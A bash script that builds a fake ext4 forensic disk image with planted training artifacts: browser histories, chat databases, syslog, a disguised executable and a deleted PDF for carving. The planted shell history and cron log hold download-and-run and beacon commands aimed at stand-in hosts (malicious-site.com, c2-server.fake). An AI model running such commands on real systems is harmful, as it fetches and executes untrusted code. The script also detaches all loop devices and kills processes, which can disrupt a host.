#!/bin/bash

# Exit on error
set -e

# Function to clean up
cleanup() {
    local mount_point="$1"
    local loop_dev="$2"
    echo "[*] Cleaning up..."
    sync
    if sudo lsof +D "$mount_point" 2>/dev/null; then
        echo "[!] Processes using $mount_point. Terminating..."
        sudo lsof +D "$mount_point" | awk 'NR>1 {print $2}' | xargs -r sudo kill -9
        sleep 2
    fi
    for i in {1..3}; do
        if sudo umount "$mount_point" 2>/dev/null; then
            echo "[*] Successfully unmounted $mount_point"
            break
        fi
        echo "[!] Unmount attempt $i failed, retrying..."
        sleep 2
    done
    sudo rmdir "$mount_point" || echo "[!] Failed to remove $mount_point, may still be in use"
    if [ -n "$loop_dev" ]; then
        sudo losetup -d "$loop_dev" 2>/dev/null || echo "[!] Failed to detach $loop_dev"
    fi
}

# Step 1: Create 1GB image
echo "[*] Creating 1GB raw disk image..."
sudo dd if=/dev/zero of=fake_forensic_image.dd bs=1M count=1024 status=progress
sudo chmod 644 fake_forensic_image.dd

# Step 2: Partition
echo "[*] Partitioning..."
sudo losetup -D
LOOP_DEV=$(sudo losetup -fP --show fake_forensic_image.dd)
if [ -z "$LOOP_DEV" ]; then
    echo "[-] Failed to set up loop device"
    exit 1
fi
sudo parted -s "$LOOP_DEV" mklabel msdos
sudo parted -s -a optimal "$LOOP_DEV" mkpart primary ext4 0% 100%
sudo losetup -d "$LOOP_DEV"

# Step 3: Format partition
echo "[*] Formatting as ext4..."
LOOP_DEV=$(sudo losetup -fP --show fake_forensic_image.dd)
PART_DEV="${LOOP_DEV}p1"
sudo mkfs.ext4 -L "ForensicDisk" "$PART_DEV"

# Step 4: Mount and populate
echo "[*] Mounting and populating filesystem..."
MOUNT_POINT="/mnt/forensic"
sudo mkdir -p "$MOUNT_POINT"
sudo mount "$PART_DEV" "$MOUNT_POINT"

# Filesystem structure
sudo mkdir -p "$MOUNT_POINT"/{bin,etc,home,usr,tmp,var/log}
sudo mkdir -p "$MOUNT_POINT"/home/{user1,user2}/{Documents,Downloads}
sudo mkdir -p "$MOUNT_POINT"/home/user1/.secret
sudo mkdir -p "$MOUNT_POINT"/home/user2/.whatsapp/Databases
sudo mkdir -p "$MOUNT_POINT"/home/user2/.telegram/tdata
sudo mkdir -p "$MOUNT_POINT"/home/user2/.mozilla/firefox/default
sudo mkdir -p "$MOUNT_POINT"/home/user2/.config/google-chrome/Default
sudo mkdir -p "$MOUNT_POINT"/home/user1/.dropbox
sudo mkdir -p "$MOUNT_POINT"/etc/NetworkManager/system-connections

# Populate artifacts (same as above)
echo "[*] Creating fake /etc/passwd..."
echo "root:x:0:0:root:/root:/bin/bash
user1:x:1000:1000:User One:/home/user1:/bin/bash
user2:x:1001:1001:User Two:/home/user2:/bin/bash" | sudo tee "$MOUNT_POINT/etc/passwd"
echo "[*] Creating suspicious shell history..."
echo -e "wget http://malicious-site.com/backdoor.exe\nchmod +x backdoor.exe\n./backdoor.exe\ncurl http://c2-server.fake/beacon" | sudo tee "$MOUNT_POINT/home/user1/.bash_history"
echo "[*] Creating suspicious executable..."
sudo tee "$MOUNT_POINT/home/user1/Documents/fake_invoice.pdf" > /dev/null <<EOF
#!/bin/bash
echo "Simulated malware executed!"
EOF
sudo chmod +x "$MOUNT_POINT/home/user1/Documents/fake_invoice.pdf"
echo "[*] Creating hidden file..."
sudo tee "$MOUNT_POINT/home/user1/.secret/hidden_payload.bin" > /dev/null <<EOF
This is a simulated encrypted payload
EOF
echo "[*] Creating Firefox browser history..."
if command -v sqlite3 >/dev/null 2>&1; then
    sudo sqlite3 "$MOUNT_POINT/home/user2/.mozilla/firefox/default/places.sqlite" \
        "CREATE TABLE moz_places (url TEXT, title TEXT, visit_count INTEGER, last_visit_date INTEGER); \
         INSERT INTO moz_places VALUES ('http://phishingsite.com/login', 'Fake Bank Login', 5, 1690000000000000); \
         INSERT INTO moz_places VALUES ('http://malware-download.net/exe', 'Malware Download', 3, 1690001000000000);"
fi
echo "[*] Creating Chrome browser history..."
sudo sqlite3 "$MOUNT_POINT/home/user2/.config/google-chrome/Default/History" \
    "CREATE TABLE urls (url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER); \
     INSERT INTO urls VALUES ('http://fake-shop.com', 'Online Shop Scam', 4, 1690002000000000); \
     INSERT INTO urls VALUES ('http://keylogger.net', 'Keylogger Install', 2, 1690003000000000);"
echo "[*] Creating WhatsApp database..."
sudo sqlite3 "$MOUNT_POINT/home/user2/.whatsapp/Databases/msgstore.db" \
    "CREATE TABLE messages (sender TEXT, message TEXT, timestamp INTEGER); \
     INSERT INTO messages VALUES ('user1', 'Download this: http://malware.com', 1690004000); \
     INSERT INTO messages VALUES ('user2', 'Sent data to fake@evil.com', 1690005000);"
echo "[*] Creating Telegram data..."
sudo tee "$MOUNT_POINT/home/user2/.telegram/tdata/messages.json" > /dev/null <<EOF
[
    {"sender": "hacker", "message": "Use backdoor.exe for access", "timestamp": "2023-08-22T10:00:00"},
    {"sender": "user2", "message": "OK, running now", "timestamp": "2023-08-22T10:01:00"}
]
EOF
echo "[*] Creating fake Dropbox folder..."
sudo tee "$MOUNT_POINT/home/user1/.dropbox/sync_log.txt" > /dev/null <<EOF
2023-08-22 10:00:00: Synced secret_data.zip to cloud
EOF
echo "[*] Creating network traces..."
sudo tee "$MOUNT_POINT/etc/NetworkManager/system-connections/malicious-wifi.nmconnection" > /dev/null <<EOF
[connection]
id=MaliciousWiFi
type=wifi
[wifi]
ssid=SuspiciousAP
EOF
sudo tee "$MOUNT_POINT/var/log/syslog" > /dev/null <<EOF
Sep 24 10:00:01 hostname sshd[1234]: Failed password for root from 192.168.1.100
Sep 24 10:01:02 hostname CRON[5678]: (user1) CMD (curl http://c2-server.fake/beacon)
EOF
echo "[*] Creating file for deletion (to test carving)..."
sudo tee "$MOUNT_POINT/tmp/deleted_document.pdf" > /dev/null <<EOF
%PDF-1.5
Simulated deleted PDF document
EOF
sudo rm "$MOUNT_POINT/tmp/deleted_document.pdf"

# Step 5: Unmount and clean up
cleanup "$MOUNT_POINT" "$LOOP_DEV"

# Step 6: Compute hash
echo "[*] Computing SHA-256 hash..."
sha256sum fake_forensic_image.dd | tee fake_forensic_image_manifest.txt

echo "[+] Fake forensic disk image created successfully!"